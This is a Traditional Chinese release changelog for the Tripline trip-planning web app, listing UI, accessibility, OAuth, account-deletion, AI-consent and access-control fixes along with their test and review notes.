- CI mobile-safari 時紅時綠的四條 e2e（#1719）：右鍵選單與 Day 方向鍵兩組由上面兩個修正根治（Linux WebKit 容器、2 CPU、不重試：四支 spec 修正前重複 3 次共 105 次紅 7 次，修正後重複 5 次共 175 次 0 紅；單看 Day 方向鍵 20 次紅 7 次 → 0）。分欄拖曳測試在 WebKit 跳過：e2e 擋掉 Google Maps 後右欄是可捲動的地圖錯誤遮罩，Linux WebKit 拖過可捲動區塊時不再送滑鼠事件（macOS WebKit 正常），拖曳邏輯由 chromium 覆蓋。

## [2.57.137] - 2026-11-14

### Fixed
- **行程列表選中卡片的圓點不再壓到眉標文字（#1717）**：拿掉封面（v2.55.89）後，原本 absolute 落在封面上的選取圓點直接疊在「日本」等眉標上；改成眉標前的行內圓點。e2e 量文字起點與眉標左緣距離鎖住。

## [2.57.136] - 2026-11-14

桌機 HIG 對齊與 Web／App 一致化（spec #1692；Web 與 App 不同處以 App 為準）。

### Added
- **桌機側欄整欄隱藏**：側欄標頭切換鈕（⌥⇧S），視窗 <1200px 自動收合、跨門檻重設手動偏好；收合時中欄推滿（#1708）。
- **側欄「我的行程」分組與常駐過濾欄**：「進行中／即將出發」一組，「過去 · N」預設折疊；已封存不列入（#1709）。
- **中欄與右欄可拖曳分隔線**：最小寬 400／360，方向鍵 ±2%、雙擊回 1:1，`role="separator"`（#1710）。
- **720–1023px 寬版**：比照 App，頂部 root tab bar＋240px 行程清單欄、帳號在左下，不再用手機底部膠囊（#1713）。
- **右鍵選單與 Delete 鍵**：timeline 列、行程卡、收藏卡、側欄行程（#1694、#1695）；收藏可用 ⌘／⇧ 點選多選（#1714）。
- **全域快捷鍵** ⌥⌘F 搜尋、⌥⇧N 新增（#1697）；**分頁標題**依頁面與行程名稱（#1696）。
- **行程清單桌機常駐搜尋欄**（工具列最左，觸控不顯示快捷鍵提示）（#1712）。

### Changed
- **選取樣式統一**：手機底部膠囊、Day tab、側欄選中改淡柔褐底＋深柔褐字＋實心圖示；聊天頁「聊天」為主、目前行程為次（ADR-0013，#1707）。
- **帳號在桌機改為置中卡片**（560×720）（#1711）。
- **以 App 為準**：聊天 Return 換行、⌘Return 送出（#1699）；Day tab「全部／Day N」，時間軸、新增景點、地圖眉標一律「Day 01」（#1700）；「行程」圖示改行李箱、手機帳號圓圈改線條人像（#1701）；深色柔褐改 `#D0A576`（#1702）。
- 側欄點行程留在原本的 tab（#1693）；觸控大螢幕上原本 hover 才出現的控制項改常駐（#1698）。

### For contributors
- 斷點集中到 `src/lib/breakpoints.ts`（720／1024／1200）；分隔線邏輯抽成 `usePaneDivider`；`isEditableTarget` 移到 `src/lib`。

## [2.57.133] - 2026-11-08

### Fixed
- **聊天輸入列與底部分頁的玻璃效果真的看得出來**：訊息區現在延伸到螢幕底，輸入列與分頁膠囊「浮」在訊息上面，模糊的是底下實際的訊息，不再是一片純色（之前 blur 數值都對，但底下沒有內容可折射，看起來像實心）。
- **輸入框多行長高時，最新一則訊息不再被蓋住**：訊息區底部留白會跟著輸入列高度調整，原本在底部的人會自動停在最新訊息（QA 實測原本會被蓋住約 100px）。
- **聊天裡友伴與 AI 看得出差別**：比照 App 的呈現——不用頭像，每則訊息上方一行名稱（「Tripline AI」／自己的帳號名／友伴的名字）；自己是淡褐色底、AI 是中性底加細框、友伴是淡靛藍底，名稱標籤也各自有色（淺色與深色都分得開，並有測試鎖定三者兩兩不同）。名稱標籤字級從 10px 提到 11px。
- **真人不能再用「Tripline AI」當名字冒充 AI**：撞名（含大小寫、全形、空白、零寬字元、`Al` 等常見變體）時標籤會加註「（成員）」；名稱只有空白或不可見字元時改用 email 前綴。

### Changed
- 自己與友伴的氣泡多了透明 1px 邊框，讓「強制色彩」模式下仍看得到氣泡輪廓。

### For contributors
- 新增 `--color-collaborator`、`--color-collaborator-text`、`--collab-bubble-mix`、`--color-chat-ai-bubble` 四個 token（放在 plain `:root`／`body.dark`，不放 `@theme`，避免被 tree-shake）。DESIGN.md「AI聊天」改寫為「比照 App 的角色呈現」。
- 測試：刪除 `chat-avatar-role-tone`（頭像已移除，前提不存在）；`chat-page-ai-avatar` 改寫並更名為 `chat-page-sender-label`；新增 `chat-role-colors-distinct`（解開 token 巢狀 `var()`／`color-mix` 比色，並要求最小色差）、`chat-composer-observer`（ResizeObserver 生命週期、貼底判斷、隱藏時不歸零）與 e2e 五條（訊息延伸到輸入列底下、留白隨輸入列長高、釘住最新訊息、手機版輸入列在分頁膠囊上方、擁有者提示條）。新增與改動的守衛都做過 mutation（改壞實作 → 轉紅）。
- 審查：8 位專家＋Red Team、對抗審查共 5 輪（Codex 未安裝，外部覆蓋缺失）。最後一輪留下兩個已知限制：名稱比對擋不住土耳其語帶點 İ 的大寫變體，以及少數不可見字元（U+FFA0、U+2062–2064 等）組成的名稱仍會顯示空白標籤；根治要在伺服端限制顯示名稱，已列為後續。
- 未驗證：真機 iPhone／Android 軟鍵盤開啟時訊息區留白（鍵盤位移 `--kb-inset` 沒有計入留白）、safe-area 是否重複計算（舊有）。

## [2.57.132] - 2026-11-03

### Added
- **版本化的「AI 資料同意」（旗標預設關閉，上線後行為完全不變）**：使用者要先同意「把行程內容交給 AI 處理」，AI 聊天、行程健檢與 AI 筆記才會執行；旅伴送出的要求需要送出者與行程擁有者**雙方**都同意。說明文字與版本由 server 提供，說明有實質更新時要重新同意。
  - **三個畫面**（沿用 owner 簽核的版型）：聊天送出被攔下時的就地同意 sheet（輸入保留、同意後自動接續送出；行程擁有者未同意時顯示「暫時無法使用」、沒有同意鈕）、開新行程的合併授權卡（「操作授權」與「資料同意」一步完成，同意前可看到說明全文）、帳號設定的「AI 與資料」（查看說明、撤回前先確認並如實說明效力）。
  - **撤回**：新的 AI 要求立即被拒絕，排隊中尚未開始的要求被終結並顯示「AI 資料同意已撤回，這個請求沒有被處理」；已開始的工作不保證能停止，已簽發的 token 不撤銷（沿用 ADR-0007，文案照實寫）。
  - **agent 取得 owner 權限 token 時再檢查一次**（`/api/oauth/mint-restricted`）：涵蓋旗標啟用前已排隊、以及撤回與建立請求同時發生漏網的請求；缺任一方同意就不簽發、請求終結並留稽核紀錄。服務／系統送出的請求只看 owner。
  - 新增資料表 `ai_data_consent_events`（只追加的同意／撤回事件，migration 0101，含 rollback）；帳號刪除會明確清掉該人的事件。

### Changed
- **交給 AI 的請求資料最小化**：對服務 token 與單一行程受限 token（agent 用的），`/api/requests` 的列表、單筆與 PATCH 回應不再帶送出者的 email（只留顯示名稱）；一般使用者的回應不變。
- API 錯誤回應可帶額外欄位（`AI_CONSENT_*` 帶 `currentVersion`／`requiredVersion`／`status`），只在 4xx 輸出，且不能覆蓋標準欄位。

### For contributors
- 對應新 api repo 的 PR（同契約、同 migration 檔名；共用 D1，**先把 0101 套到 prod 再合併本 PR**，旗標開啟前還要填妥文案的責任人、聯絡信箱、條款連結）。ADR-0012 補上「mint 是第二個執法點」。
- 測試：unit 4600+、api 1536+；新增 `tests/api/ai-data-consent*.test.ts`（4 檔）、`tests/unit/ai-data-consent-ui.test.tsx`、`chat-page-data-consent-gate.test.tsx`、`error-response-extra.test.ts`，閘門、資料最小化、撤回終結、mint 檢查、erasure、焦點與失敗路徑都做過 mutation（拿掉即轉紅）。`vitest.config.api` 是 `isolate:false`，文案以就地替換共用物件而非 `vi.mock`。
- 審查：9 位專家＋Red Team 共 4 輪、adversarial 1 輪（Codex 未安裝，外部覆蓋缺失）。最後一輪 adversarial 後的兩個小修正（撤回重試也清理、`extra` 展開順序）**未經專家重審**，已附測試與 mutation 證據（owner 同意此綁定例外）。

## [2.57.131] - 2026-11-03

### Removed
- **旅伴（companion）白名單收窄後不可達的死碼（舊入口）**：companion 白名單收窄為最小權限之後（2.57.128），收藏與 trip-pois 的 companion 專屬分支經 HTTP 已經到不了。移除 companion 解析、`companion_request_actions` 的寫入、companion rate-limit bucket、failure audit，以及 `COMPANION_QUOTA_EXCEEDED` 錯誤碼；`requireFavoriteActor` 改為只驗 `auth.userId`。一般使用者（cookie／bearer）的收藏、trip-pois、requests、trips 行為與測試完全不變；保留保留項的 10 個 companion 工具、`COMPANION_ALLOWED` 與檢查、`hasOpsScope(auth,'companion')`、api-logs 來源標記，以及 migration 與資料表。

### For contributors
- 新增守衛測試：service token 沒有 userId 打三個收藏寫入端點必須 401 且不寫資料（`requireFavoriteActor` 不驗 userId 的 mutation 原本沒有測試會紅）。刪除 `companion-resolver` 單元測試（被刪的 resolver 專屬）。7 個 mutation 全部轉紅。unit 4576、api 1468 通過；本機偶發的 DOM 測試失敗單獨重跑通過。沒有跑 gstack 的 review army。

## [2.57.130] - 2026-11-03

### Changed
- **AI 資料同意的領域詞彙與決策定案**：GLOSSARY 新增「AI 資料同意」一節（AI 操作授權、AI 資料同意、同意版本、資料同意狀態、受管制入口、雙方同意），新增 ADR-0012：同意由送出者與行程 owner 雙方持有、server 端把關、不回填舊授權、撤回沿用 ADR-0007 語意、交給 AI 的請求資料只留顯示名稱。ARCHITECTURE.md 的決策索引同步。

### For contributors
- 純文件變更；`architecture-key-decisions` 測試通過。決策來自 2026-11-03 的 `/grill-with-docs`（#1348）；責任人與聯絡信箱、Claude 帳號「改善模型」設定的核實結果仍待 owner 提供。沒有跑 gstack 的 review army。

## [2.57.129] - 2026-11-02

### Fixed
- **iOS 真機登入時授權視窗一出現就被取消**：iOS 17.4 以後，`ASWebAuthenticationSession` 用 https callback 時，callback 網域的 `apple-app-site-association` 必須有 `webcredentials` 關聯；原本只有 `applinks`，所以系統在視窗出現時就回 `CANCELED`。`apple-app-site-association` 加入 `"webcredentials": { "apps": ["8Z6WVFJ574.com.raychiu.tripline"] }`（applinks 不動）。注意 `mobile-callback` 是 Pages 的分支 alias，服務的是那個分支的建置，需要另外把該分支更新到 master 才會生效；App 端也要加對應的 `webcredentials:` entitlement 並發版。

### For contributors
- 先確認新測試對舊檔案轉紅（`webcredentials` 不存在），加入後轉綠；`mobile-oauth-migration` 7/7 通過。沒有跑 gstack 的 review army。

## [2.57.128] - 2026-11-02

### Security
- **旅伴（companion）請求的路徑白名單收窄為最小權限**：帶 `X-Request-Scope: companion` 的請求，原本除了 AI 助理真正用到的 10 個行程編輯工具外，還多放行 10 項（trip-pois 三個寫入、`PATCH /api/requests/:id`、三個 GET、收藏的新增／刪除／加入行程）。查證沒有任何呼叫者用到：唯一會送這個 header 的是 agent 的 MCP server（只對標為 companion 的工具）；App 與網站都不送；AI 的隔離 session 只能用 MCP 工具，沒有收藏或 trip-pois 工具；production 的 `companion_request_actions` 與 `system:companion` 稽核紀錄都是 0 筆（這功能從沒被用過）。現在白名單恰好等於那 10 個工具；**沒帶 companion header 的一般請求完全不受影響**。新 api 已同步收窄（trip-planner-api #45，已部署）。

### For contributors
- 先寫測試（10 條被移除路徑 → 403，紅燈 10 個）再改白名單；既有的 15 個「companion 可以用」的測試改成斷言 403、刪除 20 個現在被 gate 擋在 handler 之前而到不了的測試（含 3 個變成假綠的所有權檢查，清單在 PR 內文）。Mutation：10 條路徑逐一加回與整個 gate 拿掉都轉紅。handler 裡的 companion 程式碼已成為死碼，另案清理。沒有跑 gstack 的 review army。

## [2.57.127] - 2026-11-02

### Added
- **新 api 模式下，沒有密碼的帳號（Google 登入）也能在網站刪除帳號**：新 api 沒有 cookie，原本的「瀏覽器重新驗證」做不到。現在帳號頁在新 api 模式（`VITE_NEW_API_AUTH=1`）會先建立重新驗證 challenge、導去 Google 驗證，回到 `/account` 後以 `{ challengeId }` 刪除（不再只靠輸入 DELETE）。畫面不變，只改呼叫方式；旗標關閉（舊入口）與有密碼帳號的行為完全不變。production 目前旗標仍關、也沒有 Google 帳號，所以暫時沒有可見效果。

### For contributors
- 10 個新測試（先確認 5 個紅燈）；9 個 mutation 全部轉紅，其中「回應缺 authorizeUrl 仍導頁」一開始存活，補了「200 但格式不對」的案例後轉紅。全套 4597 個測試通過（`auth-service-token-guard` 載入時偶發 socket 錯誤，單獨重跑通過）。
- 這是 web 端；需要 api 端的 web fresh-auth（trip-planner-api 另一個 PR）部署後才會真正可用。回導參數沿用既有的 `?deleteReauth=done|failed`。沒有跑 gstack 的 review army。

## [2.57.126] - 2026-11-02

### Changed
- **ADR-0011（拆成 web、api、agent，認證改 bearer token）轉為 Accepted**，並新增「實作狀態」一節，如實記錄接受時哪些做完、哪些沒有：App 走新 api、網站旗標仍關著走舊入口（不是一次切完）；沒有 WAF（api 在 `workers.dev`，沒有 zone）；新 api 對 web 無密碼帳號的刪除尚無路徑；舊入口目前仍被網站與 agent 實際使用，所以「舊入口是旁路」這項殘留風險是生效中。ARCHITECTURE.md 的決策索引同步。

### For contributors
- 純文件變更；`architecture-key-decisions` 測試通過。沒有跑 gstack 的 review army。

## [2.57.125] - 2026-11-01

### Fixed
- **App「瀏覽器登入」的授權頁登入被瀏覽器擋掉**：網站的 CSP `connect-src` 沒有包含新 api 的網址，`/oauth/authorize` 頁一送出登入就被瀏覽器以 CSP 攔下，使用者只看到「登入失敗，請稍後再試」。現在 `connect-src` 加入新 api 的精確網址（不用 `*.workers.dev` 萬用字元）。

### For contributors
- 這個問題只有真瀏覽器會出現（單元測試與本機 dev 都不會套 CSP），是 production 往返驗證抓到的。新增守衛測試：`connect-src` 必須包含 `VITE_API_BASE_URL` 的精確 origin、不可用 `*.workers.dev`；拿掉該 origin 的 mutation 會轉紅。教訓：新增跨網域呼叫的功能，驗證清單要包含 CSP。沒有跑 gstack 的 review army。

## [2.57.124] - 2026-11-01

### Added
- **新 api 的 App「瀏覽器登入」授權頁 `/oauth/authorize`**：App 以系統瀏覽器登入時，新 api 會把使用者導到這一頁（先前網站沒有這個頁面，使用者看到空白頁）。已登入顯示「以 {名稱} 的身分繼續？」與一顆「繼續」，權限收在可展開區；未登入先顯示登入表單；有「使用其他帳號」。沒有「拒絕」按鈕——不是本人要求就直接關閉頁面。設計稿 C 經 owner 簽核。這一頁不看新 api 的登入旗標（網站其餘部分仍走舊入口），只需要 `VITE_API_BASE_URL`，由新增的 `.env.production` 提供。

### For contributors
- 13 個頁面測試（先確認頁面不存在的紅燈再實作）＋ 2 個 `.env.production` 守衛（網址必須指向 production api、`VITE_NEW_API_AUTH` 不可被打開）。Mutation 8 個全部轉紅，其中防連點的 ref 防護一開始存活，補了「同一個 act 內連點」的測試後轉紅。全套 4586 個測試通過。
- 真瀏覽器只看了登入與錯誤兩個畫面（本機 dev）；完整往返（登入→繼續→導回 callback）需要 production 的 api origin，合併部署後用臨時 @control.invalid 帳號驗證，驗證前不通知 App 端改回新 api 授權。
- 沒有跑 gstack 的 review army。

## [2.57.123] - 2026-11-01

### Added
- **公開分享連結可以在 iOS App 內開啟**：`apple-app-site-association` 的 paths 加入 `/s/*`（原本只有 `/oauth/callback` 與 `/uat/oauth/callback`），iOS 上點到 `trip-planner-dby.pages.dev/s/…` 的分享連結會開 Tripline App。Android 的 `assetlinks.json` 本來就涵蓋主站，不需改。App 端的設定（Flutter #506）尚未發版，所以這個變更在 App 發版前沒有可見效果。

### For contributors
- 先確認既有 AASA 測試對新增路徑轉紅，再更新測試：保留 callback 路徑對照，另鎖 `/s/*` 並檢查 `_routes.json` 有路由它；拿掉 `/s/*` 的 mutation 會讓測試轉紅。沒有跑 gstack 的 review army。

## [2.57.122] - 2026-10-31

> ℹ️ **Google 重新驗證目前是休眠路徑**：prod 沒有啟用 Google 登入、也沒有 Google 帳號（`auth_identities` 全是 `local`），所以現在刪帳號仍走密碼確認。日後要啟用 Google 登入時，必須先在 Google Auth Platform 啟用 `auth_time`（需 In production 與 Verified）並實測，見 ADR-0009 的 Consequences。

### Changed
- **刪除帳號需要近期重新驗證身分**：純 Google 登入的帳號不能再只靠登入狀態加輸入 `DELETE` 刪除，必須先完成同一個 Google 帳號的重新驗證（最多 5 分鐘內、一次性）。有密碼的帳號維持原本的密碼確認。Web 帳號頁與 mobile app 共用同一套規則；取消、逾時、驗證到別的帳號都會保留帳號與行程。

### Added
- **Mobile App 正式 OAuth callback 契約**：production／UAT／development 各自精確註冊 client 與 redirect（不開 wildcard、不跨環境），附 iOS／Android 的 app link 關聯檔；mobile 端以 grant 綁定的 challenge 完成刪除帳號（建立、查狀態、取消、刪除）。決策與契約摘要見 ADR-0009、ADR-0010。
- migration `0097_mobile_oauth_callbacks`（附 rollback）：只新增註冊，不覆蓋營運端自己登記的 redirect。**這是 additive migration，必須先套用到 production（與 staging）D1 再 merge。**
- migration `0098_oauth_models_user_id_index`（附 rollback）：只新增索引。**同樣是 additive migration，已於 2026-10-31 套用到 staging 與 production D1，merge 前不需再套。**

### Fixed
- **已刪除帳號的舊登入還能繼續使用**：帳號刪除會把該使用者的登入裝置紀錄整列抹除，但驗證 session 時只在「找到紀錄且已撤銷」才拒絕，找不到就放行，所以刪除前拿到的 cookie 仍會以已刪除使用者的身分通過驗證，直到 30 天到期。現在 session 帶有裝置識別卻找不到紀錄時一律視為已撤銷。沒有裝置識別的舊版 session 不受影響。這是在 staging 預覽站實際跑一次帳號刪除才發現的，單元測試沒抓到。
- 刪除帳號的抹除改為單一 D1 batch：失敗會整批回滾，帳號保持完整、同一份驗證可重試（原本逐表刪除可能留下刪到一半的狀態）。
- 開始驗證時若暫存 state 寫入失敗，challenge 會還原成可重試，不必等 5 分鐘過期。
- 取消一個已經 `failed` 的 mobile challenge 不再回 409：app 在 callback 回報失敗後送取消收尾，視為冪等的清理，回 200 且狀態仍是 `failed`。
- 同時帶有效的 session cookie 與 `Authorization: Bearer` 標頭時，刪除帳號的預覽與刪除改依「實際認證出來的身分」判斷，不再依標頭有無把已登入的瀏覽器使用者導去 mobile 路徑而被拒。
- 瀏覽器的 Google 重新驗證無法開始（沒登入、沒有 Google 身分）時，導回 `/account?deleteReauth=failed`，不再讓整頁導覽停在一頁 JSON 上。
- Mobile 授權連結被重新整理或預讀時不再卡死：challenge 在 `pending` 與 `started` 都能再開始（之前第二次一律 403 的 JSON）。不增加風險：完成流程仍要同一個 Google 帳號通過 callback，`started→verified` 只會成功一次；第二個 state 不會把已 `verified` 的 challenge 降級；第二次開始的 state 寫入失敗也不會把進行中的流程還原成 `pending`。
- 本機開發（`ENVIRONMENT=development`）可以跑 mobile 的刪除流程：callback 驗證在 development 接受 http loopback，且未設定時以 contract 的 dev 值為預設；production／preview 仍一律要 https。
- 帳號抹除不再整表掃描 `oauth_models`：新增 `$.user_id` 的表達式索引（migration `0098_oauth_models_user_id_index`，只新增索引、附 rollback），查詢計畫改為 `MULTI-INDEX OR`，兩個條件各自走索引。
- 抹除的內部 helper 把「表名」與「回報名稱」分開傳，原本靠字串特判，名稱一改就會讓該語句被當成「表不存在」而悄悄跳過刪除。

### For contributors
- 由 UAT PR #1351／#1352 移植到目前 master（原 PR #1415，migration 由 0095 改號為 0097）。Refs #1347、#1349。
- 新增守門測試：challenge 狀態矩陣（非 verified／過期／別人的／client 不符、並行只有一個成功、抹除失敗後還原、取消後 callback 重放不能復活）、migration 冪等與 rollback（含真實 snake_case token 形狀）、`.well-known` 與 `_headers`。每個守門都做過 mutation 驗證。
- Review 紀錄：四輪完整審查（specialists＋Claude adversarial）每輪都有新發現，第三次修正後已超出 3 次修正循環上限，經 owner 同意再跑第四輪；審查綁定狀態為 `incomplete`。第四輪之後的 commit 只含註解、文件與一組測試對照列，未重新審查。Codex 未安裝，無外部審查；`gstack-state-matrix` 在第四輪不可用，改為人工矩陣。
- 已知且刻意不在本 PR 處理：刪除路徑的密碼分支沒有節流（既有）、單一 5 分鐘生命週期涵蓋整個 mobile 流程、`mobile-callback…pages.dev` 只可能是本專案的 branch alias（刪掉或 force-reset 該 branch 會讓 mobile 登入與刪除全部失效）。
- 上線前必做：（1）日後啟用 Google 登入前，實測 Google 是否回傳 `auth_time`（目前休眠，不阻擋本次）；（2）callback 主機與 association 檔部署；（3）Flutter 實機 callback、背景與 cold start、取消；（4）prod／staging D1 的 0097 已於 2026-10-31 套用；（5）受控帳號刪除 smoke：密碼帳號的完整刪除已於 2026-10-31 在 staging 預覽站跑過（12 項全過）；Google 重新驗證的真實往返（拒絕、逾時、重放、跨帳號／grant）目前只有 mock 測試覆蓋，要啟用 Google 登入後才能實測。

## [2.57.121] - 2026-11-01

### Added
- **web 的 typed API client 與 SSE ticket 連線（T19，預設關閉）**：由 api 的 OpenAPI 契約（`contracts/openapi.json`）產生型別（`src/api/schema.d.ts`），`src/lib/api/client.ts` 是用 `fetch` 包的 typed client，`withAuth.ts` 接 T18 的 `apiFetch`。CI 新增 `check:api-contract`，契約與型別不同步就會紅。`VITE_NEW_API_AUTH=1` 時，`useRequestSSE` 改為先換一次性 ticket 再連線，並在 `reconnect` 事件與連線錯誤時自動重新換票（退避 1–30 秒、連續失敗 6 次放棄）；旗標關閉時走原本的程式，production 行為不變。

### For contributors
- 新增 devDependency `openapi-typescript@7.13.0`（exact；lockfile 新增 22 筆，皆來自 registry.npmjs.org、無 install script）。52 個新測試；type-level 守衛放在 `contract.typecheck.ts`，由 `npm run typecheck` 檢查。
- 沒有跑 gstack 的 specialist／adversarial review army；驗證靠測試、mutation（22 個，殺死 20 個，存活 2 個為等價變異）與 CI。

## [2.57.120] - 2026-11-01

### Added
- **web 端的新 API 登入 plumbing（T18，預設關閉）**：新增 `src/lib/auth/`——PKCE、DPoP（不可匯出的 ES256 金鑰存在 IndexedDB）、access token 只放記憶體、refresh token 放 IndexedDB、single-flight refresh（含 Web Locks）。由 `VITE_NEW_API_AUTH=1` 啟用、`VITE_API_BASE_URL` 指向新 api；旗標預設關，LoginPage 與 apiClient 都還沒接線，所以 production 行為完全不變。流量切換屬於 T21。

### For contributors
- 36 個新測試（含 `fake-oauth-api` 假 OAuth server）；全套 4921 個測試通過，CI 綠。
- 沒有跑 gstack 的 specialist／adversarial review army；只有 PR 內的測試與 CI 作為驗證。版號跳過 2.57.119，那是 #1458 已佔的號碼。

## [2.57.118] - 2026-10-31

### Fixed
- **未登入的被邀請者看得到邀請預覽了**：`InvitePage` 對還沒登入的人顯示「註冊並加入」「登入並加入」，但後端的邀請預覽（`GET /api/invitations?token=…`）一直回 401，新使用者只會看到「邀請連結無效」。現在帶 token 的預覽對匿名開放（回 200 或 410），列出 pending 邀請的 `?tripId=` 分支仍需登入，同時帶兩者視為後者。已登入的被邀請者本來就不受影響。

### For contributors
- 先寫會變紅的 HTTP 邊界測試（匿名＋無效 token → 410、匿名＋有效 token → 200 且不含 token／hash、匿名＋token＋tripId → 401），再改 middleware。Mutation：整段放行拿掉會轉紅；把放行範圍放寬到 tripId、不要求 token、改成路徑前綴、放行所有方法，測試**不會**轉紅——因為 handler 自己對 tripId 分支也 `requireAuth`，且 `invitations/` 底下沒有其他 GET 路由，這幾個是 defense-in-depth 的等價變異。
- 沒有跑 gstack 的 specialist／adversarial review army；驗證靠 6 個相關 API 測試檔（89 個）、invite-page 單元測試與 typecheck。
- 預覽公開後沒有加 rate limit；token 以 HMAC 比對，但預覽回應會帶邀請者與被邀請者的 email，這是既有設計，沒有改。

## [2.57.116] - 2026-10-31

### Changed
- **CLAUDE.md、AGENTS.md 不再引用已刪的 mockup 檔**：Design SoT 段改為「以 `DESIGN.md` 為準」。Mockup-first gate 不變（仍是 `/prototype` 產出加 owner sign-off，不依賴 repo 內的檔案）。

### For contributors
- 純文字變更，沒有跑 gstack 的 specialist／adversarial review army；只驗證了三個提到 CLAUDE.md／AGENTS.md 的 unit 測試。

## [2.57.115] - 2026-10-30

### Removed
- **`docs/` 只保留 matt 工作流需要的文件**：刪除 design-sessions（mockup 與截圖）、code-review 輪次紀錄、plans、research、runbooks、perf、monitoring、artifacts、api、backend-tasks、archive 與舊 session retro，共 213 個檔。留下 `docs/adr/`、`docs/agents/`，以及功能性資產 `docs/demo/demo-trip.json`（demo seed 與測試用）和 `docs/readme/`（README 截圖）。這些文件都還在 git history 可查。

### For contributors
- 移除只測「文件內容」的測試（uptime-monitor 文件、code-review README、archive、mockup HTML）；CLAUDE.md、AGENTS.md 拿掉指向已刪文件的連結。
- 刻意沒動：DESIGN.md 內對 mockup 的 sign-off 引用，以及 src／migrations 註解裡的 mockup 路徑（現在指向已不存在的檔案，屬歷史出處）。
- 本輪沒有跑 gstack 的 specialist／adversarial review army（純刪除加兩處指令檔連結），驗證靠 typecheck、lint、unit 4718、API 1302 與 CI。

## [2.57.113] - 2026-10-29

### Fixed
- **行程筆記 AI 生成不再 10 分鐘就被判逾時**：筆記 job 的逾時由 10 分鐘改為 100 分鐘（必須大於 contained `claude -p` 一個 tick 的最壞 90 分鐘），原本在 session 仍正常工作時就被標 `timed_out`（prod 實測約 41% 陣亡率，完成的 job 有跑到 101 分鐘的）。等待文案改為「通常 2–15 分鐘，行程較大時可能更久」，避免使用者誤以為卡住而重按。

### For contributors
- 由舊 PR #1224 更新而來：`_noteAi.ts` 的收屍結構已被 master 重構，這裡只同步逾時訊息為 100 分鐘；`tp-request-note-ai-contract` 的守衛由「> ORPHAN_MAX_AGE_MS」改為由 `PRINT_MAX_ROUNDS × PRINT_RUN_TIMEOUT_MS` 推算（已 mutation 驗證：改成 +80 分鐘轉紅）。
- migration 0091 的欄位 DEFAULT 仍是 +10 分鐘，刻意不改（見測試內註解）。

## [2.57.112] - 2026-10-29

### Changed
- **AI 聊天的兜底輪詢由 10 分鐘改為 5 分鐘**：即時觸發失敗（例如 Cloudflare 回 530）時，請求最多等 5 分鐘就會被 api-server 撿起（原本最多 10 分鐘）；告警文案裡過時的「15min」一併改成 5min。

### Fixed
- **AI 執行 log 的脫敏補強**：輸出超過上限被截斷時，先整段脫敏再丟掉結尾 4KB，token 若剛好跨在截斷點上不會再把前半截寫進 log；log 上限改以 bytes 計（原本以字元計，中文最多會到約 3MB）。

### For contributors
- 更正 2.57.111 的一句話：「失敗時聊天仍沒有明確失敗提示」不正確——聊天頁本來就會對 `failed` 請求顯示失敗訊息（`conversation.ts` 的 `terminationText`），已查證無需新增 UI。
- 已知取捨：若某請求在 `started:false`（佈置／spawn 例外）下每輪都沒開始，重試頻率隨兜底變為 5 分鐘一次。
- 本輪 review 在最後一個純註解 commit（`requests.ts` 的 5min 註解）之前完成，該 commit 之後未重跑 review。

## [2.57.111] - 2026-10-29

### Fixed
- **AI 聊天的第二則訊息不再卡住**：以前 AI 處理完一則訊息後，同一行程接著送的訊息要等 90 分鐘孤兒上限才被收掉並標為逾時。現在每則請求用獨立的 `claude -p` 處理，跑完即結束，同一輪內新到的請求會接著處理（單次最多 3 輪），沒處理到的會明確標為失敗而不是空等。
- **舊路徑漏掉的暫存目錄**：api-server 啟動時清掉上一代遺留的 contained run 目錄與殘留 process（上線時一次清掉 39 個，目錄內含該次請求的短效 token）。

### Changed
- 行程相關請求（`/tp-request`）一律走 `claude -p`，不再開 tmux REPL；`/tp-daily-check` 仍走原 tmux 路徑。無 feature flag。
- 單輪上限 30 分鐘、150 turns；逾時先 SIGTERM（sudo 會轉送）、10 秒後 SIGKILL，並保證收屍與清目錄。

### For contributors
- 新增 `scripts/lib/print-run.ts`（`superviseRun`）、`scripts/lib/print-run-sweep.ts`（啟動清掃）；`request-worker` 的 `runContainedPrint` 為必要依賴，移除 `createContainedSession`／`watchContainedSession`。
- `scripts/` 不在 repo tsconfig 內，新增 `print-run-types.test.ts` 以 `tsc --strict` 守門。
- 已知限制見 `scripts/tp-request-contained/README.md`「已知限制」；ADR-0007 補 2026-10-27 addendum。另有兩個 Low：原始輸出超過 2MB 時 redaction 對跨界 token 前綴無效、log 截斷以字元計非 bytes。
- 失敗時聊天仍沒有明確失敗提示（獨立缺口，未處理）。

## [2.57.110] - 2026-10-29

### Fixed
- **每日健檢不再把「使用者自己取消的請求」報成警告**：在聊天按「停止等待」取消的請求，10/28、10/29 連兩天被列成未完成請求（#285、#288）。現在 15 分鐘內就取消的不再列入；等滿 15 分鐘才放棄的照樣報，因為那通常代表 AI 沒回（10/27 #285 就是這種情況）。只認「已失敗且標記取消」的請求，還在排隊或處理中的請求一律照報。

### For contributors
- 新增 `tests/unit/daily-check-request-errors.test.ts`：用 in-memory SQLite 跑真實 SQL，涵蓋很快取消、久等取消、open/processing 掛 cancelled、`terminal_reason` 為 NULL 與其他終結原因；每個條件都以 mutation 驗證過會轉紅。
- 已知限制：取消後若該請求再被 PATCH（例如 worker 遲到完成），`updated_at` 會往後推，很快取消的請求可能重新被報出（多報方向，與修正前行為相同）；要精確需另存取消時間。

## [2.57.109] - 2026-10-26

### Fixed
- **手機上點標題的行程下拉不再被切掉**：390px 寬時選單左側有 50px 在畫面外、360px 寬有 80px，行程名稱讀不全。現在選單一律夾在視窗內（含手機 200% 縮放的 195px）。
- **共編設定頁底部的「角色」選項不再被底部分頁列蓋住**：新增成員時要選的共編／檢視，原本落在浮動 tab bar 底下而且捲不出來。行程列表與收藏頁捲到底時，最後一張卡也不再被蓋住。
- **文字對比**：「登入裝置」頁的「已連結的應用」連結原本是瀏覽器預設藍，手動選深色時幾乎看不見；地圖 marker 的編號、行前須知的急難電話（110／119）在淺深色下都補到 4.5:1 以上。
- **鍵盤**：行程上的「編輯起訖時間」視窗現在可以按 Esc 關閉（並存檔）；桌機右欄開著時，一次 Esc 只關這個視窗，不會連整個面板一起關掉。
- **大字型與 200% 縮放**：頁面標題、標題列行程名、地圖卡片的字原本是固定像素，調大系統字級時標題不動、內文變大；現在會等比放大（100% 下尺寸不變）。手機 200% 縮放時底部分頁列不再比畫面寬而切掉聊天與收藏。
- **手機操作**：地圖的日期分頁、聊天送出鈕、收藏篩選與帳號「編輯名稱」的點擊範圍都擴到 44px（外觀不變）；日期分頁溢出時邊緣有漸層提示還能橫向捲動，鍵盤聚焦時漸層會取消以免吃掉焦點環；收藏頁的「地區」「類型」兩排篩選各加了列標籤。
